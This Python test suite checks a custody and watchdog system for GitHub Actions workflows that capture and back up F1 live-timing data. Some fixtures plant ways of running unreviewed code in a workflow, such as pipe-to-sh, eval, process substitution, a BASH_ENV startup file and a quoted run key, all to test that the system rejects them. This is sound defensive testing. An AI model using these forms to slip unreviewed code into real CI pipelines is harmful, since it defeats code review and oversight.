            "assignment prefix": b"          X=1 bash scripts/live_capture/env.sh\n",
            "python -c": b"          python -c 'import runpy'\n",
            "python -m": b"          python -m live_capture\n",
            "python stdin": b"          python - < scripts/live_capture/x.py\n",
            "command substitution": b'          echo "$(cat scripts/live_capture/env.sh)"\n',
            "backticks": b"          echo `sh scripts/live_capture/env.sh`\n",
            "heredoc": b"          cat <<EOF\n",
            "process substitution": b"          grep x <(sh scripts/live_capture/env.sh)\n",
            "eval": b"          eval \"$CMD\"\n",
            "make": b"          make copy\n",
            "pip install": b"          pip install -e .\n",
            "gh extension": b"          gh my-extension run\n",
            "subshell": b"          (sh scripts/live_capture/env.sh)\n",
            "pipe to sh": b"          echo hi | sh\n",
        }
        whole_file = {
            "local action": (b"      - uses: actions/checkout@v6\n", b"      - uses: ./.github/actions/local\n      - uses: actions/checkout@v6\n"),
            "docker action": (b"      - uses: actions/checkout@v6\n", b"      - uses: docker://alpine:3\n      - uses: actions/checkout@v6\n"),
            "shell override": (b"        if: always()\n        env:\n          GDRIVE", b"        if: always()\n        shell: bash scripts/live_capture/wrap.sh {0}\n        env:\n          GDRIVE"),
            "working directory": (b"        if: always()\n        env:\n          GDRIVE", b"        if: always()\n        working-directory: scripts\n        env:\n          GDRIVE"),
            "defaults": (b"jobs:\n", b"defaults:\n  run:\n    shell: bash\njobs:\n"),
            "folded run": (b"        run: |\n          python scripts/live_capture/f1_2027_drive_relay_v1.py", b"        run: >\n          python scripts/live_capture/f1_2027_drive_relay_v1.py"),
        }
        cases = {k: self.with_workflow(FakeRepo.tree(), before=v) for k, v in helper_forms.items()}
        cases.update({k: self.with_workflow(FakeRepo.tree(), replace=v) for k, v in whole_file.items()})
        for name, tree in cases.items():
            repo = FakeRepo({self.CAP: tree, self.LATER: dict(tree)}, ahead={(self.CAP, self.LATER)})
            with self.assertRaises(wd.CodeIdentityError, msg=name):
                wd.executed_code(repo, self.CAP)
            self.assertEqual(self.problem(self.later_copy(repo)),
                             ("UNVERIFIED_COPY_RUN_PROVENANCE", "COPY_CODE_UNVERIFIABLE"), name)
            # Second layer: even if such a workflow were (wrongly) listed as reviewed,
            # the shape check still refuses it. Test-only approval, never in production.
            approved = wd.REVIEWED_COPY_WORKFLOW_BLOBS | {git_blob(tree[self.WF])}
            with mock.patch.object(wd, "REVIEWED_COPY_WORKFLOW_BLOBS", approved):
                with self.assertRaises(wd.CodeIdentityError, msg=name) as ctx:
                    wd.executed_code(repo, self.CAP, {})
                self.assertNotEqual(str(ctx.exception), "COPY_WORKFLOW_NOT_REVIEWED", name)

    def test_codex_r1_quoted_run_key_and_bash_env_fixtures_fail_closed_end_to_end(self):
        """Codex 2026-12-18 18:57 ET: a quoted "run" key and a BASH_ENV startup file each
        executed an unlisted helper; only that helper changed; custody was VERIFIED."""
        helper = "scripts/live_capture/review_helper.sh"
        base = FakeRepo.tree()
        w = base[self.WF]
        variants = {
            "quoted_run": w.replace(
                b"      - name: Second copy to Drive",
                b'      - name: Synthetic harmless helper\n'
                b'        "run": source scripts/live_capture/review_helper.sh\n'
                b"      - name: Second copy to Drive", 1),
            "bash_env": w.replace(
                b"      GH_TOKEN:",
                b"      BASH_ENV: ${{ github.workspace }}/scripts/live_capture/review_helper.sh\n"
                b"      GH_TOKEN:", 1),
        }
        for name, modified in variants.items():
            self.assertNotEqual(modified, w, name)
            cap = dict(base, **{self.WF: modified, helper: b"export REVIEW_MARKER=baseline\n"})
            later = dict(cap, **{helper: b"export REVIEW_MARKER=changed\n"})
            self.assertEqual({p for p in cap if cap[p] != later[p]}, {helper})
            repo = FakeRepo({self.CAP: cap, self.LATER: later}, ahead={(self.CAP, self.LATER)})
            with self.assertRaises(wd.CodeIdentityError, msg=name):
                wd.executed_code(repo, self.CAP, {})
            r = self.later_copy(repo)
            self.assertEqual(self.problem(r),
                             ("UNVERIFIED_COPY_RUN_PROVENANCE", "COPY_CODE_UNVERIFIABLE"), name)
            self.assertEqual(r["custody_status"], "FAIL_SECOND_COPY_NOT_VERIFIED", name)

    def test_identical_but_unreviewed_workflow_is_not_trusted(self):
        """Equal is not reviewed: a harmless comment edit present at both commits still fails."""
        tree = FakeRepo.tree()
        tree[self.WF] = tree[self.WF] + b"# harmless trailing comment\n"
        repo = FakeRepo({self.CAP: tree, self.LATER: dict(tree)}, ahead={(self.CAP, self.LATER)})
        with self.assertRaises(wd.CodeIdentityError) as ctx:
            wd.executed_code(repo, self.CAP, {})
        self.assertEqual(str(ctx.exception), "COPY_WORKFLOW_NOT_REVIEWED")
        self.assertEqual(self.problem(self.later_copy(repo)),
                         ("UNVERIFIED_COPY_RUN_PROVENANCE", "COPY_CODE_UNVERIFIABLE"))

    def test_the_real_copy_workflow_is_the_reviewed_one(self):
        """Production binding: the repository's copy workflow blob is on the reviewed list."""
        self.assertIn(git_blob(FakeRepo.tree()[self.WF]), wd.REVIEWED_COPY_WORKFLOW_BLOBS)
        self.assertEqual(wd.REVIEWED_COPY_WORKFLOW_BLOBS,
                         frozenset({"67ae06aea00b1b263c322b3ea813e77752728fcf"}))

    def test_reviewed_workflow_shape_is_accepted_unchanged(self):
        wf = FakeRepo.tree()[self.WF].decode()
        self.assertEqual(wd.workflow_entry_scripts(wf),
                         ["scripts/live_capture/f1_2027_capture_watchdog_v1.py",
                          "scripts/live_capture/f1_2027_drive_relay_v1.py"])
        same_cap = FakeRepo({self.CAP: FakeRepo.tree()})
        self.assertEqual(len(wd.executed_code(same_cap, self.CAP)), 5)

    def test_untrusted_copy_alert_does_not_claim_the_data_is_gone(self):
        """P410-R3: a provenance or pending failure means no TRUSTED copy, not a missing copy."""
        trees = {self.CAP: FakeRepo.tree(), self.LATER: FakeRepo.tree()}
        r = self.later_copy(FakeRepo(trees))
        body = wd.alert_body(r, session_id="2027_bahrain_race", drill=False, watchdog_run_url="u",
                             runs_base_url="r", report_artifact="a", mention="@F1Lllewellyn")
        self.assertNotIn("one place only", body)
        self.assertIn("no TRUSTED, verified Drive second copy", body)
        self.assertIn("COPY_LINEAGE_UNVERIFIABLE", body + json.dumps(r))
        for text in wd.CUSTODY_MEANING.values():
            self.assertNotIn("one place only", text)

    def test_contradictory_success_receipts_rejected(self):
        """Codex: manifest error=RELAY_ERROR with reused_existing='not boolean' passed."""
        good = real_drive_report(self.zip_a)
        bad = {
            "MANIFEST_RECEIPT": dict(good, manifest=dict(good["manifest"], error="RELAY_ERROR")),
            "MANIFEST_RECEIPT ": dict(good, manifest=dict(good["manifest"], reused_existing="not boolean")),
            "PART_RECEIPT": dict(good, parts=[dict(good["parts"][0], error="RELAY_ERROR")]),
            "PART_RECEIPT ": dict(good, parts=[dict(good["parts"][0], reused_existing=None)]),
            "PART_RECEIPT  ": dict(good, parts=[dict(good["parts"][0], attempts=0)]),
            "CONTRADICTORY_ERROR": dict(good, error_category="X"),
        }
        bad["PART_RECEIPT   "] = dict(good, parts=[dict(good["parts"][0], index=1)])
        for why, rep in bad.items():
            ok, got = relay.validate_success_report(rep, session_id="2027_bahrain_race", replica="a",
                                                    run_id="11", attempt="1", drill=False)
            self.assertEqual((ok, got), (False, why.strip()), why)
            r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup(rep))
            self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_RECEIPT", why)

    def test_truncated_copy_report_catalog_is_not_trusted(self):
        real = wd.paged

        def paged(fetch, path, key):
            items, more = real(fetch, path, key)
            return items, more or path.startswith("actions/runs/500/")
        with mock.patch.object(wd, "paged", paged):
            r = self.assess([(self.name_a, self.zip_a)], **self.verified_setup())
        self.assertEqual(r["verified"][0]["second_copy"], "UNVERIFIED_REPORT_CATALOG_TRUNCATED")

    def test_relay_cli_records_its_producer(self):
        env = {"GITHUB_RUN_ID": "500", "GITHUB_RUN_ATTEMPT": "1", "GITHUB_SHA": "abc1230000000000000000000000000000000000",
               "GITHUB_WORKFLOW_REF": producer_of(500)["workflow_ref"]}
        with tempfile.TemporaryDirectory() as tmp:
            rep = Path(tmp) / "r.json"
            with mock.patch.dict(os.environ, env, clear=True), mock.patch("sys.stdout", io.StringIO()):
                relay.main(["--input-dir", tmp + "/none", "--session-id", "2027_bahrain_race",
                            "--replica", "a", "--run-id", "11", "--attempt", "1", "--report", str(rep)])
            self.assertEqual(json.loads(rep.read_text())["producer"], producer_of(500))

    def test_armer_and_watchdog_wire_the_terminal_check(self):
        armer = (WORKFLOWS / "f1-2027-live-capture-armer.yml").read_text()
        self.assertIn("steps.plan.outputs.action == 'custody_check'", armer)
        self.assertIn("steps.plan.outputs.action == 'custody_check' && 'terminal' || 'first'", armer)
        self.assertIn('-f "inputs[phase]=$PHASE"', armer)
        wdw = (WORKFLOWS / "f1-2027-live-capture-watchdog.yml").read_text()
        self.assertIn("options: [first, terminal]", wdw)
        self.assertIn('--phase "$PHASE"', wdw)
        self.assertEqual(cal.CUSTODY_CHECK_DELAY_MIN, 120)
        self.assertNotIn("schedule:", armer + wdw)


class BackstopTests(unittest.TestCase):
    NOW = "2027-03-13T00:00:00Z"

    def fetch(self, titles, truncate=None, branch="main", created="2027-03-12T22:00:00Z"):
        def f(path, **_):
            status = "in_progress" if "in_progress" in path else "queued"
            page = int(path.rsplit("page=", 1)[1]) if "page=" in path else 1
            if truncate == status:
                return json.dumps({"workflow_runs": [
                    {"status": status, "display_title": "unrelated", "head_branch": branch,
                     "created_at": created}] * 100}).encode()
            runs = [{"status": status, "display_title": t, "head_branch": branch,
                     "created_at": created} for t in titles.get(status, [])]
            return json.dumps({"workflow_runs": runs if page == 1 else []}).encode()
        return f

    def run_backstop(self, now=None, **kw):
        return wd.backstop(records(), T(now or self.NOW), fetch=self.fetch(**kw))

    def test_dormant_season_needs_no_chain(self):
        r = self.run_backstop("2027-02-01T00:00:00Z", titles={})
        self.assertEqual((r["status"], r["missing_chains"]), ("OK", []))

    def test_missing_chain_near_session_fails_and_rearms(self):
        r = self.run_backstop(titles={"in_progress": ["F1 2027 armer chain a season"]})
        self.assertEqual((r["status"], r["missing_chains"]), ("FAIL_CHAIN_BROKEN_REARMING", ["b"]))

    def test_truncated_listing_never_restarts_a_chain(self):
        r = self.run_backstop(titles={}, truncate="in_progress")
        self.assertEqual(r["status"], "FAIL_CHAIN_LIVENESS_UNKNOWN")
        self.assertEqual(r["missing_chains"], [])
        self.assertEqual(r["unconfirmed_chains"], ["a", "b"])
        self.assertTrue(r["liveness_catalog_truncated"])

    def test_drill_stale_or_branch_chains_do_not_count(self):
        for kw in ({"titles": {"in_progress": ["F1 2027 armer chain a DRILL"],
                               "queued": ["F1 2027 armer chain b DRILL"]}},
                   {"titles": {"in_progress": ["F1 2027 armer chain a season",
                                               "F1 2027 armer chain b season"]},
                    "branch": "claude/some-branch"},
                   {"titles": {"in_progress": ["F1 2027 armer chain a season",
                                               "F1 2027 armer chain b season"]},
                    "created": "2027-03-12T10:00:00Z"}):
            with self.subTest(kw=list(kw)):
                self.assertEqual(self.run_backstop(**kw)["missing_chains"], ["a", "b"])

    def test_both_chains_alive_no_duplicate_rearm(self):
        r = self.run_backstop(titles={"in_progress": ["F1 2027 armer chain a season"],
                                      "queued": ["F1 2027 armer chain b season"]})
        self.assertEqual((r["status"], r["missing_chains"]), ("OK", []))

    def test_unverified_soon_fails_health(self):
        titles = {"in_progress": ["F1 2027 armer chain a season", "F1 2027 armer chain b season"]}
        r = self.run_backstop("2027-03-25T00:00:00Z", titles=titles, created="2027-03-24T22:00:00Z")
        self.assertEqual(r["status"], "FAIL_CALENDAR_UNVERIFIED_SOON")


class WorkflowGuardTests(unittest.TestCase):
    """The new workflows must not depend on cron to start a capture, and must
    keep credentials away from drills and logs."""

    def text(self, name):
        return (WORKFLOWS / name).read_text()

    def test_capture_and_armer_have_no_schedule(self):
        for name in ("f1-2027-live-capture.yml", "f1-2027-live-capture-armer.yml",
                     "f1-2027-live-capture-watchdog.yml"):
            self.assertNotIn("schedule:", self.text(name), name)

    def test_secrets_only_in_capture_and_never_for_drills(self):
        for path in WORKFLOWS.glob("f1-2027-live-capture*.yml"):
            body = path.read_text()
            if path.name == "f1-2027-live-capture.yml":
                self.assertIn("inputs.drill_anchor == '' && secrets.F1_USERNAME || ''", body)
                self.assertIn("inputs.drill_anchor == '' && secrets.F1_PASSWORD || ''", body)
                rest = body.replace("secrets.F1_USERNAME", "").replace("secrets.F1_PASSWORD", "")
                self.assertNotIn("secrets.", rest)
            elif path.name == "f1-2027-live-capture-drive-copy.yml":
                # Drive relay secrets only, in the copy step (drills too: synthetic
                # bytes only). Provider credentials never reach this workflow.
                self.assertEqual(body.count("secrets.GDRIVE_RELAY_URL"), 1)
                self.assertEqual(body.count("secrets.GDRIVE_RELAY_SECRET"), 1)
                rest = body.replace("secrets.GDRIVE_RELAY_URL", "").replace("secrets.GDRIVE_RELAY_SECRET", "")
                self.assertNotIn("secrets.", rest)
            else:
                self.assertNotIn("secrets.", body, path.name)
            self.assertIn("persist-credentials: false", body)

    def test_inputs_reach_shell_only_through_env(self):
        for path in WORKFLOWS.glob("f1-2027-live-capture*.yml"):
            for line in path.read_text().splitlines():
                stripped = line.strip()
                if "${{ inputs." in stripped and not stripped.startswith(("run-name", "group", "name:", "if:")):
                    self.assertRegex(stripped, r"^[A-Z_]+: \$\{\{|^F1_(USERNAME|PASSWORD):|^name: ", path.name + ": " + stripped)

    def test_failed_dispatch_keeps_cursor_for_retry(self):
        body = self.text("f1-2027-live-capture-armer.yml")
        self.assertIn("steps.dispatch_capture.outcome == 'failure' || steps.dispatch_watchdog.outcome == 'failure'", body)
        self.assertIn('NEXT_CURSOR="$CURSOR"', body)
        # Fault injection only in drills, and always cleared on re-arm.
        self.assertIn('[ -n "$DRILL_ANCHOR" ] && [ "$DRILL_FAULT" = "capture_dispatch_fails_once" ]', body)
        self.assertIn('-f "inputs[drill_fault]=none"', body)

    def test_existing_2026_workflows_untouched(self):
        for name in ("f1-qatar-2026-original-packet-custody.yml",
                     "f1-qatar-2026-original-packet-watchdog.yml",
                     "f1_autopilot_patch_receiver.yml", "f1_1c_repository_dispatch_catchall.yml"):
            self.assertTrue((WORKFLOWS / name).exists(), name)


class AlertBodyTests(unittest.TestCase):
    """Codex A4: the alert must say what the report shows was retained."""

    def body(self, report, drill=True):
        return wd.alert_body(report, session_id="drill_X_1", drill=drill,
                             watchdog_run_url="https://gh/r/actions/runs/9",
                             runs_base_url="https://gh/r/actions/runs",
                             report_artifact="f1-2027-watchdog-drill_X_1-9-1")

    def entry(self, **over):
        e = {"artifact": "f1-2027-capture-drill_X_1-a-11-1", "artifact_id": 101, "run_id": 11,
             "run_attempt": 1, "replica": "a", "artifact_digest": "sha256:" + "ab" * 32,
             "reason": "CAPTURED_ORIGINAL_BYTES_PARTIAL", "complete_window": False}
        e.update(over)
        return e

    def test_partial_says_bytes_were_retained(self):
        text = self.body({"status": "PARTIAL_ORIGINAL_BYTES_RETAINED",
                          "verified": [self.entry(), self.entry(replica="b", artifact_id=102)],
                          "rejected": []})
        self.assertIn("Verified original bytes WERE retained", text)
        self.assertIn("not green", text)
        self.assertNotIn("No verified original bytes", text)
        self.assertIn("id 101", text)
        self.assertIn("id 102", text)
        self.assertIn("partial window", text)
        self.assertIn("https://gh/r/actions/runs/11 attempt 1", text)
        self.assertIn("DRILL", text)

    def test_missed_with_unverified_fragments(self):
        text = self.body({"status": "FAIL_MISSED_CAPTURE_WINDOW", "verified": [],
                          "rejected": [self.entry(reason="ARTIFACT_LAYOUT", complete_window=False)]})
        self.assertIn("no verified original bytes are retained", text)
        self.assertIn("raw unverified fragments", text)
        self.assertIn("ARTIFACT_LAYOUT", text)
        self.assertNotIn("No capture artifact for this session was found at all", text)
        self.assertNotIn("partial window", text)   # unverified: no coverage claim

    def test_missed_with_no_artifact(self):
        text = self.body({"status": "FAIL_MISSED_CAPTURE_WINDOW", "verified": [], "rejected": []},
                         drill=False)
        self.assertIn("No capture artifact for this session was found at all", text)
        self.assertIn("LIVE session", text)
        self.assertNotIn("DRILL", text)

    def test_unknown_states_never_claim_a_miss(self):
        for status in ("FAIL_CATALOG_TRUNCATED", "FAIL_CUSTODY_EVIDENCE_UNAVAILABLE",
                       "FAIL_WATCHDOG_ERROR"):
            text = self.body({"status": status, "verified": [], "rejected": []})
            self.assertIn("UNKNOWN", text, status)
            self.assertNotIn("No capture artifact for this session was found at all", text)
        for report in (None, {}, {"status": 7}, "garbage"):
            text = self.body(report)
            self.assertIn("UNKNOWN", text)
            self.assertIn("not proof of a miss", text)

    def test_cli_reads_report_and_missing_report(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "report.json"
            path.write_text(json.dumps({"status": "PARTIAL_ORIGINAL_BYTES_RETAINED",
                                        "verified": [self.entry()], "rejected": []}))
            out = io.StringIO()
            with mock.patch("sys.stdout", out):
                self.assertEqual(wd.main(["alert-body", "--session-id", "drill_X_1",
                                          "--drill-anchor", "2026-12-17T09:41:00Z",
                                          "--report", str(path)]), 0)
            self.assertIn("WERE retained", out.getvalue())
            out = io.StringIO()
            with mock.patch("sys.stdout", out):
                wd.main(["alert-body", "--session-id", "s", "--report", str(Path(tmp) / "none.json")])
            self.assertIn("UNKNOWN", out.getvalue())
            self.assertFalse((Path(tmp) / "none.json").exists())

    def test_mention_goes_first_and_only_if_valid(self):
        report = {"status": "FAIL_MISSED_CAPTURE_WINDOW", "verified": [], "rejected": []}
        args = dict(session_id="s", drill=True, watchdog_run_url="u", runs_base_url="r",
                    report_artifact="a")
        text = wd.alert_body(report, mention="@F1Lllewellyn", **args)
        self.assertTrue(text.startswith("@F1Lllewellyn capture alert"))
        for bad in ("", "F1Lllewellyn", "@a b", "@-x", "@" + "a" * 40, "@x\n@y"):
            self.assertNotIn("capture alert, please look", wd.alert_body(report, mention=bad, **args), bad)

    def test_workflow_mentions_owner_in_alert_and_fallback(self):
        body = (WORKFLOWS / "f1-2027-live-capture-watchdog.yml").read_text()
        self.assertIn("ALERT_MENTION: '@F1Lllewellyn'", body)
        self.assertIn('"$ALERT_MENTION" "$SESSION_ID"', body)

    def test_workflow_uses_status_specific_body(self):
        body = (WORKFLOWS / "f1-2027-live-capture-watchdog.yml").read_text()
        self.assertNotIn("No verified original bytes were found for this window", body)
        self.assertIn("alert-body", body)
        self.assertIn('grep -Fxq "$TITLE"', body)   # deduplication kept
        self.assertIn("if: failure()", body)        # partial stays non-green and alerts


if __name__ == "__main__":
    unittest.main()
